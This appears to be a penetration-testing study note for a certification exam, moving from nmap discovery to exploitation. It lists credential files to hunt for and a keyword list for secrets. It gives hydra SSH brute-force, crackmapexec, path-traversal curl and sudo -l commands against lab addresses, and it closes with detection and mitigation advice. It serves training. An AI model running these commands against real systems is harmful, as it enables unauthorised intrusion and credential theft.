```markdown
---
tags:
  - cpts
  - penetration-testing
  - "Network Scanning"
date: "2023-11-07"
status: complete
difficulty: intermediate
---

# Network Scanning

> **🎯 Objective:** Conduct a thorough network scan to identify live hosts and open services.

---

## 📋 Overview

The objective of this phase is to gather as much information about the target network as possible. This includes identifying active IP addresses, running services, and potential vulnerabilities.

**Key Concepts:**
- Network Scanning
- Port Scanning
- Service Enumeration

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
nmap -sn 192.168.1.0/24
```

### Service-Specific Enumeration
```bash
nmap -sV -p- 192.168.1.10
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `creds.txt` / `credentials.xml` | Plaintext credentials |
| `backup.zip` / `*.bak` / `*.old` | Forgotten sensitive data |
| `KeePass (*.kdbx)` | Password database |
| `web.config` / `config.php` | DB connection strings |
| `groups.xml` / `services.xml` | GPP Password (cpassword) |
| `id_rsa` / `id_ed25519` | SSH private keys |
| `database.yml` / `.env` | Framework DB configs |
| `*.vpn` / `*.ovpn` | VPN profiles |
| `unattend.xml` / `sysprep.inf` | Windows unattend creds |
| `NTDS.dit` / `SAM` / `SYSTEM` | Domain hash extraction |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Unpatched Services | Service can be exploited to gain unauthorized access. | High |
| Open Ports with Default Configurations | Potential for exploitation due to lack of security measures. | Medium |
| Weak Authentication Mechanisms | Credentials can be easily guessed or brute-forced. | High |

### Misconfiguration Checklist
- [ ] Unpatched services
- [ ] Open ports without proper firewall rules
- [ ] Weak authentication mechanisms

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: SSH Brute Force
```bash
hydra -l admin -P /usr/share/wordlists/rockyou.txt ssh://192.168.1.10
```

### Attack Vector 2: SMB Enumeration
```bash
crackmapexec smb 192.168.1.10 -u users.txt -p passwords.txt --shares
```

### Attack Vector 3: HTTP Directory Traversal
```bash
curl http://192.168.1.10/../../../../etc/passwd
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
sudo -l
```

### Persistence & Lateral Movement
```bash
crackmapexec smb 192.168.1.10 -u admin -p password --priv
```

---

## 🗺️ Exam Mental Model

```text
Network Scanning -> Initial Reconnaissance (nmap -sn) -> Service-Specific Enumeration (nmap -sV)
-> Vulnerability Identification (unpatched services, open ports, weak auth) -> Exploitation (hydra, crackmapexec, curl)
-> Post-Exploitation (sudo -l, crackmapexec --priv)
```

> [!SUCCESS] Network Scanning Rule of Thumb
> Always start with a broad network scan to identify live hosts before diving into detailed service enumeration.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| SSH Brute Force | Intrusion Detection System (IDS) alerts on multiple failed login attempts. | Implement strong password policies and enable account lockout after a certain number of failed attempts. |
| SMB Enumeration | Security Information and Event Management (SIEM) logs unusual SMB traffic patterns. | Harden SMB configurations, restrict access to necessary users only, and monitor for unauthorized access attempts. |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Use `nmap` for initial reconnaissance and detailed service enumeration.
> 2. Identify unpatched services and weak authentication mechanisms as high-priority vulnerabilities.
> 3. Employ tools like Hydra and CrackMapExec for targeted exploitation.

---

## 🔗 Related Topics

- [[Network Scanning Techniques]]
- [[Service Enumeration Methods]]
- [[Exploitation Tools]]

---

## 🧪 Practice

- [ ] HTB Room: NetworkScan
- [ ] CTF Challenge: SMBEnumeration
- [ ] Reproduce exploit manually without tools
```